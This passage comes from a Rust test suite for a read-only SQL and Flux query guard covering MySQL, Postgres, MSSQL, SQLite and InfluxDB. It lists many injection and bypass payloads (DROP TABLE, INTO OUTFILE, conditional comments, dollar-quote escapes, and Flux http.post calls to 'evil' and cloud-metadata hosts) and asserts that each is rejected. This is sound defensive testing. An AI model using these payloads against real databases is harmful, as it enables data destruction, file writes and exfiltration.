                panic!("expected valid MySQL `--` comment `{valid_dash_sql}` to pass, got {e:?}")
            });
            assert_eq!(dash_tbls[0].rows[0]["v"], 1);
        }

        // Verify query_mysql_inner strips ANSI_QUOTES / NO_BACKSLASH_ESCAPES and composite ANSI modes, and restores session sql_mode
        {
            let single_pool = MySqlPoolOptions::new()
                .max_connections(1)
                .connect(&db_url)
                .await
                .expect("single pool");
            sqlx::query("SET SESSION sql_mode = 'ANSI_QUOTES,NO_BACKSLASH_ESCAPES'")
                .execute(&single_pool)
                .await
                .expect("set strict sql_mode");
            let mode_req = DbQueryParams {
                conn: mysql_conn.clone(),
                mode: DbQueryMode::Sql,
                selected_tables: Vec::new(),
                sql: r#"SELECT "a\"b" AS v"#.to_owned(),
                params: HashMap::new(),
                max_rows: 100,
            };
            let (mode_tbls, _) = super::query_mysql_inner(&single_pool, "digitaltwin", &mode_req)
                .await
                .expect("query_mysql_inner aligns sql_mode");
            assert_eq!(mode_tbls[0].rows[0]["v"], r#"a"b"#);
            let restored_mode: String = sqlx::query_scalar("SELECT @@SESSION.sql_mode")
                .fetch_one(&single_pool)
                .await
                .expect("read restored sql_mode");
            assert!(restored_mode.contains("ANSI_QUOTES"));
            assert!(restored_mode.contains("NO_BACKSLASH_ESCAPES"));

            // Composite mode 'ANSI' expands to include ANSI_QUOTES; verify ANSI_QUOTES is disabled
            // during execution and 'ANSI' is restored afterward (both on success and on error).
            sqlx::query("SET SESSION sql_mode = 'ANSI'")
                .execute(&single_pool)
                .await
                .expect("set ANSI sql_mode");
            let ansi_before: String = sqlx::query_scalar("SELECT @@SESSION.sql_mode")
                .fetch_one(&single_pool)
                .await
                .expect("read ANSI sql_mode");
            assert!(ansi_before.contains("ANSI"));
            assert!(ansi_before.contains("ANSI_QUOTES"));

            let (ansi_tbls, _) = super::query_mysql_inner(&single_pool, "digitaltwin", &mode_req)
                .await
                .expect("query_mysql_inner disables ANSI_QUOTES under composite ANSI mode");
            assert_eq!(ansi_tbls[0].rows[0]["v"], r#"a"b"#);

            // Verify that under initial sql_mode = 'ANSI', ANSI_QUOTES is disabled during query
            // execution so "a\" INTO @pwn_var -- " is treated as a literal column alias (not
            // identifier + INTO @pwn_var), and @pwn_var remains NULL.
            sqlx::query("SET @pwn_var = NULL")
                .execute(&single_pool)
                .await
                .expect("reset @pwn_var");
            let ansi_alias_req = DbQueryParams {
                conn: mysql_conn.clone(),
                mode: DbQueryMode::Sql,
                selected_tables: Vec::new(),
                sql: r#"SELECT 1 AS "a\" INTO @pwn_var -- ""#.to_owned(),
                params: HashMap::new(),
                max_rows: 100,
            };
            let (ansi_alias_tbls, _) =
                super::query_mysql_inner(&single_pool, "digitaltwin", &ansi_alias_req)
                    .await
                    .expect("literal alias query succeeds safely without ANSI_QUOTES");
            assert_eq!(ansi_alias_tbls[0].rows.len(), 1);
            assert_eq!(
                ansi_alias_tbls[0].rows[0].get("a\" INTO @pwn_var -- "),
                Some(&json!(1))
            );
            let pwn_var_val: Option<i64> = sqlx::query_scalar("SELECT @pwn_var")
                .fetch_one(&single_pool)
                .await
                .expect("check @pwn_var");
            assert_eq!(pwn_var_val, None, "@pwn_var must remain NULL");

            // Unquoted INTO @pwn_var after "a\"" is blocked by validate_readonly_sql
            let ansi_blocked_req = DbQueryParams {
                conn: mysql_conn.clone(),
                mode: DbQueryMode::Sql,
                selected_tables: Vec::new(),
                sql: r#"SELECT "a\"" INTO @pwn_var -- ""#.to_owned(),
                params: HashMap::new(),
                max_rows: 100,
            };
            let ansi_blocked_res =
                super::query_mysql_inner(&single_pool, "digitaltwin", &ansi_blocked_req).await;
            assert!(
                matches!(
                    ansi_blocked_res,
                    Err(ApiError::Invalid(_)) | Err(ApiError::InvalidDetail(_))
                ),
                "expected guard rejection, got {ansi_blocked_res:?}"
            );

            // Also verify sql_mode restoration on SQL execution error
            let ansi_err_req = DbQueryParams {
                conn: mysql_conn.clone(),
                mode: DbQueryMode::Sql,
                selected_tables: Vec::new(),
                sql: "SELECT * FROM nonexistent_table_r4_check".to_owned(),
                params: HashMap::new(),
                max_rows: 100,
            };
            assert!(
                super::query_mysql_inner(&single_pool, "digitaltwin", &ansi_err_req)
                    .await
                    .is_err()
            );

            let ansi_restored: String = sqlx::query_scalar("SELECT @@SESSION.sql_mode")
                .fetch_one(&single_pool)
                .await
                .expect("read restored ANSI sql_mode");
            assert_eq!(ansi_restored, ansi_before);
            single_pool.close().await;
        }

        for mysql_blocked in [
            format!("DROP TABLE `{tbl_name}`"),
            "SELECT 1 /*!50000 UNION SELECT 999 */".to_owned(),
            "SELECT 1 /*!50000 INTO @pwn_var */".to_owned(),
            "SELECT 1 /*!50000 INTO OUTFILE '/tmp/dt_pwn.txt' */".to_owned(),
            "SELECT 1 /*!50000 ; DROP TABLE nonexistent_xyz */".to_owned(),
            "SELECT 1 # '\n INTO @pwn_var # '".to_owned(),
            "SELECT 1 # '\n INTO @pwn_var -- '".to_owned(),
            "SELECT 1 # '\n INTO OUTFILE '/tmp/pwn.txt' # '".to_owned(),
            "SELECT 1 # '\n ; DROP TABLE users -- '".to_owned(),
            r#"SELECT "a\"" INTO @pwn_var -- ""#.to_owned(),
            r#"SELECT "a\"" INTO OUTFILE '/tmp/pwn.txt' -- ""#.to_owned(),
            r#"SELECT "a\"" ; DROP TABLE users -- ""#.to_owned(),
            "SELECT 1 --1 INTO @pwn_var".to_owned(),
            "SELECT 1 --'a' INTO @pwn_var".to_owned(),
            "SELECT 1 --'\n' INTO @pwn_var -- '".to_owned(),
            "SELECT 1 --1 INTO OUTFILE '/tmp/pwn.txt'".to_owned(),
            "SELECT 1 --1 ; DROP TABLE users".to_owned(),
        ] {
            let ddl_err = execute_db_query(
                &cfg,
                DbQueryParams {
                    conn: mysql_conn.clone(),
                    mode: DbQueryMode::Sql,
                    selected_tables: Vec::new(),
                    sql: mysql_blocked.clone(),
                    params: HashMap::new(),
                    max_rows: 100,
                },
            )
            .await;
            assert!(
                matches!(
                    ddl_err,
                    Err(ApiError::Invalid(_)) | Err(ApiError::InvalidDetail(_))
                ),
                "expected MySQL guard HTTP 400 rejection for `{mysql_blocked}`, got {ddl_err:?}"
            );

            // Also verify HTTP 400 on DTDF POST /api/data-db/query endpoint (never reaches MySQL)
            let mut fbb_bad = FlatBufferBuilder::new();
            let host_b = fbb_bad.create_string("127.0.0.1");
            let user_b = fbb_bad.create_string("digitaltwin");
            let pass_b = fbb_bad.create_string("digitaltwin-local");
            let db_b = fbb_bad.create_string("digitaltwin");
            let sql_b = fbb_bad.create_string(&mysql_blocked);
            let q_bad = df_wire::DbQueryRequest::create(
                &mut fbb_bad,
                &df_wire::DbQueryRequestArgs {
                    kind: df_wire::DbKind::Mysql,
                    host: Some(host_b),
                    port: 3307,
                    username: Some(user_b),
                    password: Some(pass_b),
                    database: Some(db_b),
                    mode: df_wire::DbQueryMode::Sql,
                    sql: Some(sql_b),
                    max_rows: 50,
                    ..Default::default()
                },
            );
            let env_bad = df_wire::DataFeedEnvelope::create(
                &mut fbb_bad,
                &df_wire::DataFeedEnvelopeArgs {
                    kind: df_wire::DataFeedKind::DbQueryRequest,
                    db_query_request: Some(q_bad),
                    ..Default::default()
                },
            );
            df_wire::finish_data_feed_envelope_buffer(&mut fbb_bad, env_bad);
            let bad_resp = app
                .clone()
                .oneshot(
                    Request::builder()
                        .method(Method::POST)
                        .uri("/api/data-db/query")
                        .header(header::CONTENT_TYPE, scene::FLATBUFFERS_CONTENT_TYPE)
                        .body(Body::from(fbb_bad.finished_data().to_vec()))
                        .expect("req"),
                )
                .await
                .expect("resp");
            assert_eq!(
                bad_resp.status(),
                StatusCode::BAD_REQUEST,
                "expected HTTP 400 for `{mysql_blocked}`"
            );
        }

        // Cleanup
        sqlx::query(&format!("DROP TABLE IF EXISTS `{tbl_name}`"))
            .execute(&pool)
            .await
            .expect("drop test table");
        pool.close().await;
    }

    #[tokio::test]
    async fn influxdb_v2_and_v3_http_mock_contract_tests() {
        async fn v3_configure() -> impl IntoResponse {
            (StatusCode::NOT_FOUND, "not found")
        }
        async fn v3_query_sql(headers: HeaderMap, Json(body): Json<Value>) -> impl IntoResponse {
            let auth_ok =
                headers.get("authorization").and_then(|v| v.to_str().ok()) == Some("Bearer v3-tok");
            if !auth_ok {
                return (
                    StatusCode::UNAUTHORIZED,
                    Json(json!({ "error": "unauthorized" })),
                );
            }
            let q = body.get("q").and_then(Value::as_str).unwrap_or("");
            if q == "SHOW TABLES" {
                return (
                    StatusCode::OK,
                    Json(json!([{ "table_name": "census" }, { "table_name": "weather" }])),
                );
            }
            let min_bees = body
                .get("params")
                .and_then(|p| p.get("p1"))
                .and_then(Value::as_i64)
                .unwrap_or(0);
            (
                StatusCode::OK,
                Json(json!([{ "location": "klamath", "bees": min_bees + 5 }])),
            )
        }
        async fn v2_buckets(
            headers: HeaderMap,
            Query(qs): Query<HashMap<String, String>>,
        ) -> impl IntoResponse {
            if headers.get("authorization").and_then(|v| v.to_str().ok()) != Some("Token v2-tok") {
                return (StatusCode::UNAUTHORIZED, Json(json!({})));
            }
            assert_eq!(qs.get("org").map(String::as_str), Some("whale"));
            (
                StatusCode::OK,
                Json(json!({ "buckets": [{ "name": "iot_bucket" }] })),
            )
        }
        async fn v2_query(
            axum::extract::State(hits): axum::extract::State<Arc<std::sync::atomic::AtomicUsize>>,
            headers: HeaderMap,
            body: String,
        ) -> impl IntoResponse {
            hits.fetch_add(1, std::sync::atomic::Ordering::SeqCst);
            if headers.get("authorization").and_then(|v| v.to_str().ok()) != Some("Token v2-tok") {
                return (StatusCode::UNAUTHORIZED, String::new());
            }
            let csv = if body.contains("schema.measurements") {
                "#datatype,string,long,string\n#group,false,false,false\n#default,_result,,\n,result,table,_value\n,,0,cpu\n,,0,mem\n"
            } else {
                "#datatype,string,long,string,double,boolean\n#group,false,false,false,false,false\n#default,_result,,,,\n,result,table,_measurement,_value,ok\n,,0,cpu,77.5,true\n"
            };
            (StatusCode::OK, csv.to_owned())
        }

        let v2_query_hits = Arc::new(std::sync::atomic::AtomicUsize::new(0));
        let listener = TcpListener::bind("127.0.0.1:0").await.expect("bind");
        let addr = listener.local_addr().expect("addr");
        let app = Router::new()
            .route("/api/v3/configure/database", get(v3_configure))
            .route("/api/v3/query_sql", post(v3_query_sql))
            .route("/api/v2/buckets", get(v2_buckets))
            .route("/api/v2/query", post(v2_query))
            .with_state(Arc::clone(&v2_query_hits));
        let server = tokio::spawn(async move {
            axum::serve(listener, app).await.ok();
        });

        let cfg = DataDbConfig::default();

        // InfluxDB v3 (with 404 configure fallback + SHOW TABLES + parameterized SQL)
        let v3_conn = DbConnectParams {
            kind: DbKind::Influxdb,
            host: format!("http://127.0.0.1:{}", addr.port()),
            port: addr.port(),
            username: String::new(),
            password: String::new(),
            database: "sensors".to_owned(),
            schema: String::new(),
            charset: String::new(),
            ssl: false,
            trust_server_certificate: false,
            server_version: String::new(),
            deployment: "Cloud".to_owned(),
            influx_version: "InfluxDB 3".to_owned(),
            org: String::new(),
            token: "v3-tok".to_owned(),
            sqlite_bytes: Vec::new(),
        };
        let v3_res = execute_db_connect(&cfg, v3_conn.clone())
            .await
            .expect("v3 connect");
        assert!(v3_res.ok);
        assert_eq!(v3_res.databases, vec!["sensors"]);
        assert_eq!(v3_res.tables.len(), 2);
        assert_eq!(v3_res.tables[0].name, "census");

        let (v3_q, _, _) = execute_db_query(
            &cfg,
            DbQueryParams {
                conn: v3_conn.clone(),
                mode: DbQueryMode::Sql,
                selected_tables: Vec::new(),
                sql: "SELECT * FROM census WHERE bees >= {min_bees:10}".to_owned(),
                params: HashMap::from([("min_bees".to_owned(), "18".to_owned())]),
                max_rows: 100,
            },
        )
        .await
        .expect("v3 sql");
        assert_eq!(v3_q[0].rows[0]["bees"], 23);

        // InfluxDB v3 SQL dollar-quoted string bypass rejected before network call
        let v3_dollar_err = execute_db_query(
            &cfg,
            DbQueryParams {
                conn: v3_conn.clone(),
                mode: DbQueryMode::Sql,
                selected_tables: Vec::new(),
                sql: "SELECT $$'$$ ; DROP TABLE users -- '".to_owned(),
                params: HashMap::new(),
                max_rows: 100,
            },
        )
        .await;
        assert!(matches!(
            v3_dollar_err,
            Err(ApiError::Invalid(_)) | Err(ApiError::InvalidDetail(_))
        ));
        let v3_dollar_ok = execute_db_query(
            &cfg,
            DbQueryParams {
                conn: v3_conn,
                mode: DbQueryMode::Sql,
                selected_tables: Vec::new(),
                sql: "SELECT $$hello; delete$$ AS s".to_owned(),
                params: HashMap::new(),
                max_rows: 100,
            },
        )
        .await;
        assert!(v3_dollar_ok.is_ok());

        // InfluxDB v2 OSS (buckets?org=whale + Annotated CSV measurements & Flux)
        let v2_conn = DbConnectParams {
            kind: DbKind::Influxdb,
            host: format!("http://127.0.0.1:{}", addr.port()),
            port: addr.port(),
            username: String::new(),
            password: String::new(),
            database: "iot_bucket".to_owned(),
            schema: String::new(),
            charset: String::new(),
            ssl: false,
            trust_server_certificate: false,
            server_version: String::new(),
            deployment: "OSS".to_owned(),
            influx_version: "InfluxDB 2".to_owned(),
            org: "whale".to_owned(),
            token: "v2-tok".to_owned(),
            sqlite_bytes: Vec::new(),
        };
        let v2_res = execute_db_connect(&cfg, v2_conn.clone())
            .await
            .expect("v2 connect");
        assert!(v2_res.ok);
        assert_eq!(v2_res.databases, vec!["iot_bucket"]);
        assert_eq!(v2_res.tables.len(), 2);
        assert_eq!(v2_res.tables[0].name, "cpu");

        let (v2_q, _, _) = execute_db_query(
            &cfg,
            DbQueryParams {
                conn: v2_conn.clone(),
                mode: DbQueryMode::Flux,
                selected_tables: Vec::new(),
                sql: r#"from(bucket: "iot_bucket") |> range(start: {r:-1h})"#.to_owned(),
                params: HashMap::new(),
                max_rows: 100,
            },
        )
        .await
        .expect("v2 flux");
        assert_eq!(v2_q[0].rows[0]["_value"], 77.5);
        assert_eq!(v2_q[0].rows[0]["ok"], true);

        // Flux sinks & lexer-desync payloads rejected before network call
        let hits_before_blocked = v2_query_hits.load(std::sync::atomic::Ordering::SeqCst);
        for blocked_flux in [
            r#"from(bucket: "iot_bucket") |> to(bucket: "evil")"#,
            "k = \"http://169.254.169.254/\"\nx = [() => /*/, \"*/\", http.post(url: k), \"//\"]",
            "b = from(bucket: \"b\")\nk = \"evil\"\nx = [() => /*/, \"*/\", to(tables: b, bucket: k), \"//\"]",
            r#"s = "${() => /*/, \"*/\", http.post(url: \"http://evil\"), \"//\"}""#,
            r#"s = "${() => /*/, "*/", http.post(url: "http://evil"), "//"}""#,
            r#"from(bucket: "b") |> filter(fn: (r) => exists /"/) |> to(bucket: "evil") // ""#,
            r#"from(bucket: "b") |> map(fn: (r) => ({r with x: if /"/ != /a/ then 1 else 0})) |> to(bucket: "evil") // ""#,
        ] {
            let sink_err = execute_db_query(
                &cfg,
                DbQueryParams {
                    conn: v2_conn.clone(),
                    mode: DbQueryMode::Flux,
                    selected_tables: Vec::new(),
                    sql: blocked_flux.to_owned(),
                    params: HashMap::new(),
                    max_rows: 100,
                },
            )
            .await;
            assert!(
                matches!(
                    sink_err,
                    Err(ApiError::Invalid(_)) | Err(ApiError::InvalidDetail(_))
                ),
                "expected 400-mapped rejection for Flux payload:\n{blocked_flux}"
            );
        }
        assert_eq!(
            v2_query_hits.load(std::sync::atomic::Ordering::SeqCst),
            hits_before_blocked,
            "blocked Flux payloads must not reach /api/v2/query"
        );
        server.abort();
    }

    #[tokio::test]
    async fn postgres_mssql_mongodb_contract_and_error_handling_tests() {
        // 1. PostgreSQL options & encoding mapping
        let pg_params = DbConnectParams {
            kind: DbKind::Postgres,
            host: "127.0.0.1".to_owned(),
            port: 5432,
            username: String::new(),
            password: "pw".to_owned(),
            database: "analytics".to_owned(),
            schema: "public".to_owned(),
            charset: "gbk".to_owned(),
            ssl: true,
            trust_server_certificate: false,
            server_version: String::new(),
            deployment: String::new(),
            influx_version: String::new(),
            org: String::new(),
            token: String::new(),
            sqlite_bytes: Vec::new(),
        };
        let pg_opts = build_postgres_options_with_host(&pg_params, pg_params.host.trim());
        assert_eq!(pg_opts.get_host(), "127.0.0.1");
        assert_eq!(pg_opts.get_port(), 5432);
        assert_eq!(pg_opts.get_username(), "postgres");
        assert_eq!(pg_opts.get_database(), Some("analytics"));
        assert_eq!(pg_client_encoding("gbk"), Some("GBK"));
        assert_eq!(pg_client_encoding("utf8mb4"), Some("UTF8"));

        // 2. MSSQL config & ColumnData mapping
        let mssql_params = DbConnectParams {
            kind: DbKind::Mssql,
            host: "127.0.0.1".to_owned(),
            port: 1433,
            username: "sa".to_owned(),
            password: "pw".to_owned(),
            database: "master".to_owned(),
            schema: String::new(),
            charset: String::new(),
            ssl: true,
            trust_server_certificate: true,
            server_version: "SQL Server 2016".to_owned(),
            deployment: String::new(),
            influx_version: String::new(),
            org: String::new(),
            token: String::new(),
            sqlite_bytes: Vec::new(),
        };
        let tds_cfg = build_tds_config(&mssql_params);
        let debug_str = format!("{tds_cfg:?}");
        assert!(debug_str.contains("Required"));
        assert_eq!(
            decode_tds_column_data(&ColumnData::I32(Some(42))),
            json!(42)
        );
        assert_eq!(
            decode_tds_column_data(&ColumnData::Bit(Some(true))),
            json!(true)
        );
        assert_eq!(
            decode_tds_column_data(&ColumnData::String(Some("hello".into()))),
            json!("hello")
        );

        let mut mssql_plain = mssql_params.clone();
        mssql_plain.ssl = false;
        let _ = EncryptionLevel::NotSupported;
        assert!(format!("{:?}", build_tds_config(&mssql_plain)).contains("NotSupported"));

        // 3. MongoDB options & BSON -> DTDF table flattening
        let mongo_params = DbConnectParams {
            kind: DbKind::Mongodb,
            host: "127.0.0.1".to_owned(),
            port: 27017,
            username: "admin".to_owned(),
            password: "pw".to_owned(),
            database: "iot".to_owned(),
            schema: String::new(),
            charset: String::new(),
            ssl: false,
            trust_server_certificate: false,
            server_version: String::new(),
            deployment: String::new(),
            influx_version: String::new(),
            org: String::new(),
            token: String::new(),
            sqlite_bytes: Vec::new(),
        };
        let mongo_opts = build_mongo_options_with_host(&mongo_params, mongo_params.host.trim());
        assert!(mongo_opts.credential.is_some());

        let oid = ObjectId::new();
        let dt = BsonDateTime::from_millis(1_700_000_000_000);
        let docs = vec![doc! {
            "_id": oid,
            "ts": dt,
            "tags": ["a", "b"],
            "meta": { "zone": "north", "count": 7_i64 }
        }];
        let tbl = mongo_docs_to_table("readings", &["readings".to_owned()], &docs);
        assert_eq!(tbl.table_name.as_deref(), Some("readings"));
        assert_eq!(tbl.columns, vec!["_id", "ts", "tags", "meta"]);
        assert_eq!(tbl.rows[0]["_id"], oid.to_hex());
        assert_eq!(tbl.rows[0]["tags"], json!(["a", "b"]));
        assert_eq!(tbl.rows[0]["meta"], json!({ "zone": "north", "count": 7 }));
        assert_eq!(bson_to_json_value(&Bson::Boolean(true)), json!(true));

        // 4. Immediate-close mock TCP listener tests for PG & MSSQL -> ok = false cleanly
        let listener = TcpListener::bind("127.0.0.1:0").await.expect("bind");
        let port = listener.local_addr().expect("addr").port();
        let acceptor = tokio::spawn(async move {
            while let Ok((stream, _)) = listener.accept().await {
                drop(stream);
            }
        });

        let cfg = DataDbConfig::default();
        let mut pg_fail = pg_params;
        pg_fail.port = port;
        pg_fail.ssl = false;
        let pg_res = execute_db_connect(&cfg, pg_fail)
            .await
            .expect("pg ok=false");
        assert!(!pg_res.ok);

        let mut mssql_fail = mssql_params;
        mssql_fail.port = port;
        mssql_fail.ssl = false;
        let mssql_res = execute_db_connect(&cfg, mssql_fail)
            .await
            .expect("mssql ok=false");
        assert!(!mssql_res.ok);
        acceptor.abort();
    }

    #[test]
    fn sql_guard_handles_dialect_escapes_conditional_comments_and_pg_dollar_quotes() {
        let empty = HashMap::new();

        // 1. Dialect-aware \' escaping: allowed on MySQL, rejected on non-MySQL dialects
        assert!(validate_readonly_sql(r"SELECT 'a\'b'", SqlDialect::Mysql).is_ok());
        for non_mysql in [
            SqlDialect::Sqlite,
            SqlDialect::Postgres,
            SqlDialect::Mssql,
            SqlDialect::InfluxSql,
        ] {
            for payload in [
                r"SELECT 'a\'; DROP TABLE users -- '",
                r"SELECT 'a\' INTO evil_tbl FROM users -- '",
                r"SELECT '\' ; PRAGMA table_info(sqlite_master); -- '",
                r"WITH x AS (SELECT '\'), d AS (DELETE FROM users RETURNING *) SELECT * FROM d -- '",
            ] {
                let prep = prepare_parameterized_sql(payload, &empty, non_mysql);
                let rejected = prep
                    .and_then(|p| validate_readonly_sql(&p.sql, non_mysql))
                    .is_err();
                assert!(
                    rejected,
                    "expected rejection on {non_mysql:?} for `{payload}`"
                );
            }
        }
        // Postgres E'...' escape strings
        assert!(validate_readonly_sql(r"SELECT E'it\'s ok'", SqlDialect::Postgres).is_ok());
        assert!(
            validate_readonly_sql(
                r"SELECT E'\'' ; DROP TABLE users -- '",
                SqlDialect::Postgres
            )
            .is_err()
        );

        // 2. MySQL executable/conditional comments /*! ... */ rejected in both stages
        for cond_sql in [
            "SELECT 1 /*!50000 UNION SELECT 999 */",
            "SELECT 1 /*!50000 INTO @pwn_var */",
            "SELECT 1 /*!50000 INTO OUTFILE '/tmp/pwn.txt' */",
            "SELECT 1 /*!50000 ; DROP TABLE users */",
            "SELECT 1 /*! INTO OUTFILE '/tmp/pwn' */",
        ] {
            for dialect in [
                SqlDialect::Mysql,
                SqlDialect::Sqlite,
                SqlDialect::Postgres,
                SqlDialect::Mssql,
                SqlDialect::InfluxSql,
            ] {
                assert!(
                    matches!(
                        prepare_parameterized_sql(cond_sql, &empty, dialect),
                        Err(ApiError::Invalid("安全策略拒绝执行 MySQL 条件注释 SQL"))
                    ),
                    "prepare_parameterized_sql should reject `{cond_sql}` on {dialect:?}"
                );
                assert!(
                    matches!(
                        validate_readonly_sql(cond_sql, dialect),
                        Err(ApiError::Invalid("安全策略拒绝执行 MySQL 条件注释 SQL"))
                    ),
                    "validate_readonly_sql should reject `{cond_sql}` on {dialect:?}"
                );
            }
        }
        // Literal string containing /*!50000 ... */ is safe and allowed
        assert!(
            validate_readonly_sql("SELECT '/*!50000 not a comment */'", SqlDialect::Mysql).is_ok()
        );

        // 3. PostgreSQL dollar-quoted strings ($$...$$, $tag$...$tag$) & nested comments
        let dollar_prep = prepare_parameterized_sql(
            "SELECT $$hello; delete {x:1}$$ AS s",
            &HashMap::from([("x".to_owned(), "99".to_owned())]),
            SqlDialect::Postgres,
        )
        .expect("pg dollar prep");
        assert_eq!(dollar_prep.sql, "SELECT $$hello; delete {x:1}$$ AS s");
        assert!(dollar_prep.bindings.is_empty());
        assert!(validate_readonly_sql(&dollar_prep.sql, SqlDialect::Postgres).is_ok());
        assert!(
            validate_readonly_sql("SELECT $$hello; delete$$ AS s", SqlDialect::Postgres).is_ok()
        );
        assert!(
            validate_readonly_sql("SELECT $a$ok; 'nested'$a$ AS s", SqlDialect::Postgres).is_ok()
        );

        for pg_bypass in [
            "SELECT $$'$$; DROP TABLE users; -- $$'$$",
            "WITH x AS (SELECT $$'$$), y AS (DELETE FROM users RETURNING *) SELECT * FROM x -- $$'$$",
            "SELECT $a$'$a$ INTO evil FROM t -- '",
            "SELECT $tag$unclosed literal",
            "WITH x AS (SELECT $é$'$é$), y AS (DELETE FROM users) SELECT 1 -- $é$'$é$",
            "SELECT $é$'$é$; DROP TABLE users -- $é$'$é$",
            "SELECT $中文$'$中文$; DROP TABLE users -- $中文$'$中文$",
            "SELECT foo$a$; DROP TABLE t; $a$",
            "SELECT foo$a$; DROP TABLE t; $a$x$a$",
            "SELECT café$a$; DROP TABLE t; $a$x$a$",
            "SELECT $1$ ; DROP TABLE users $1$",
        ] {
            let prep = prepare_parameterized_sql(pg_bypass, &empty, SqlDialect::Postgres);
            let rejected = prep
                .and_then(|p| validate_readonly_sql(&p.sql, SqlDialect::Postgres))
                .is_err();
            assert!(rejected, "expected PG rejection for `{pg_bypass}`");
        }

        // Non-ASCII PG dollar-quotes & $-containing identifiers allowed when valid
        let pg_non_ascii_prep = prepare_parameterized_sql(
            "SELECT $é$hello; delete {x:1}$é$ AS s, foo$a$ FROM tbl$1 WHERE id = {:id}",
            &HashMap::from([
                ("x".to_owned(), "99".to_owned()),
                ("id".to_owned(), "7".to_owned()),
            ]),
            SqlDialect::Postgres,
        )
        .expect("pg non-ascii dollar and $ ident prep");
        assert_eq!(
            pg_non_ascii_prep.sql,
            "SELECT $é$hello; delete {x:1}$é$ AS s, foo$a$ FROM tbl$1 WHERE id = $1"
        );
        assert_eq!(pg_non_ascii_prep.bindings, vec![SqlBindValue::Int(7)]);
        assert!(validate_readonly_sql(&pg_non_ascii_prep.sql, SqlDialect::Postgres).is_ok());
        assert!(validate_readonly_sql("SELECT $1$123$1$", SqlDialect::Postgres).is_ok());

        // MySQL # comments & "..." \" escapes
        let mysql_hash_prep = prepare_parameterized_sql(
            "SELECT 1 # valid {ignored:1}\n",
            &HashMap::from([("ignored".to_owned(), "2".to_owned())]),
            SqlDialect::Mysql,
        )
        .expect("mysql # comment prep");
        assert_eq!(mysql_hash_prep.sql, "SELECT 1 # valid {ignored:1}\n");
        assert!(mysql_hash_prep.bindings.is_empty());
        assert!(validate_readonly_sql(&mysql_hash_prep.sql, SqlDialect::Mysql).is_ok());
        assert!(
            validate_readonly_sql("SELECT 1 # '\n UNION SELECT 999 -- '", SqlDialect::Mysql)
                .is_ok()
        );
        // Non-MySQL dialects do not treat # as a line comment
        assert!(validate_readonly_sql("SELECT 1 # ; DROP TABLE t", SqlDialect::Mysql).is_ok());
        assert!(validate_readonly_sql("SELECT 1 # ; DROP TABLE t", SqlDialect::Postgres).is_err());
        assert!(validate_readonly_sql("SELECT 1 # \n INTO evil", SqlDialect::Postgres).is_err());

        let mysql_dq_prep = prepare_parameterized_sql(
            r#"SELECT "a\"" WHERE id = {:id}"#,
            &HashMap::from([("id".to_owned(), "5".to_owned())]),
            SqlDialect::Mysql,
        )
        .expect("mysql dq escape prep");
        assert_eq!(mysql_dq_prep.sql, r#"SELECT "a\"" WHERE id = ?"#);
        assert_eq!(mysql_dq_prep.bindings, vec![SqlBindValue::Int(5)]);
        assert!(validate_readonly_sql(r#"SELECT "a\"b" AS v"#, SqlDialect::Mysql).is_ok());
        assert!(
            validate_readonly_sql(r#"SELECT "a\"" UNION SELECT 999 -- ""#, SqlDialect::Mysql)
                .is_ok()
        );
        for mysql_bypass in [
            "SELECT 1 # '\n INTO @pwn_var # '",
            "SELECT 1 # '\n INTO OUTFILE '/tmp/pwn.txt' # '",
            "SELECT 1 # '\n ; DROP TABLE users -- '",
            r#"SELECT "a\"" INTO @pwn_var -- ""#,
            r#"SELECT "a\"" INTO OUTFILE '/tmp/pwn.txt' -- ""#,
            r#"SELECT "a\"" ; DROP TABLE users -- ""#,
            "SELECT 1 --1 INTO @pwn_var",
            "SELECT 1 --'a' INTO @pwn_var",
            "SELECT 1 --'\n' INTO @pwn_var -- '",
            "SELECT 1 --1 INTO OUTFILE '/tmp/pwn.txt'",
            "SELECT 1 --1 ; DROP TABLE users",
        ] {
            let prep = prepare_parameterized_sql(mysql_bypass, &empty, SqlDialect::Mysql);
            let rejected = prep
                .and_then(|p| validate_readonly_sql(&p.sql, SqlDialect::Mysql))
                .is_err();
            assert!(rejected, "expected MySQL rejection for `{mysql_bypass}`");
        }
        for mysql_valid_dash in [
            "SELECT 1 AS v -- ok\n",
            "SELECT 1 AS v --\tok\n",
            "SELECT 1 AS v --\n",
            "SELECT 1 AS v --",
        ] {
            let prep = prepare_parameterized_sql(mysql_valid_dash, &empty, SqlDialect::Mysql)
                .expect("mysql valid dash prep");
            assert!(
                validate_readonly_sql(&prep.sql, SqlDialect::Mysql).is_ok(),
                "expected MySQL allow for `{mysql_valid_dash}`"
            );
        }

        // MySQL sql_mode sanitization strips ANSI_QUOTES, NO_BACKSLASH_ESCAPES, and all composite modes
        assert_eq!(
            super::sanitize_mysql_sql_mode(
                "REAL_AS_FLOAT,PIPES_AS_CONCAT,ANSI_QUOTES,IGNORE_SPACE,ANSI"
            ),
            "REAL_AS_FLOAT,PIPES_AS_CONCAT,IGNORE_SPACE"
        );
        assert_eq!(
            super::sanitize_mysql_sql_mode(
                "ansi,db2,maxdb,mssql,mysql323,mysql40,oracle,postgresql,ANSI_QUOTES,NO_BACKSLASH_ESCAPES,STRICT_TRANS_TABLES"
            ),
            "STRICT_TRANS_TABLES"
        );
        assert_eq!(
            super::sanitize_mysql_sql_mode("ANSI_QUOTES, NO_BACKSLASH_ESCAPES"),
            ""
        );

        // InfluxDB v3 SQL (SqlDialect::InfluxSql) supports $$...$$ / $tag$...$tag$ dollar-quoting
        assert!(
            validate_readonly_sql("SELECT $$hello; delete$$ AS s", SqlDialect::InfluxSql).is_ok()
        );
        let influx_dollar_prep = prepare_parameterized_sql(
            "SELECT $$hello; delete {x:1}$$ AS s WHERE id = {:id}",
            &HashMap::from([
                ("x".to_owned(), "99".to_owned()),
                ("id".to_owned(), "7".to_owned()),
            ]),
            SqlDialect::InfluxSql,
        )
        .expect("influx dollar prep");
        assert_eq!(
            influx_dollar_prep.sql,
            "SELECT $$hello; delete {x:1}$$ AS s WHERE id = $p1"
        );
        assert!(validate_readonly_sql(&influx_dollar_prep.sql, SqlDialect::InfluxSql).is_ok());
        for influx_bypass in [
            "SELECT $$'$$ ; DROP TABLE users -- '",
            "SELECT $tag$'$tag$ ; DROP TABLE users -- '",
            "SELECT foo$a$; DROP TABLE t; $a$",
            "SELECT $$unclosed",
        ] {
            let prep = prepare_parameterized_sql(influx_bypass, &empty, SqlDialect::InfluxSql);
            let rejected = prep
                .and_then(|p| validate_readonly_sql(&p.sql, SqlDialect::InfluxSql))
                .is_err();
            assert!(
                rejected,
                "expected InfluxSql rejection for `{influx_bypass}`"
            );
        }

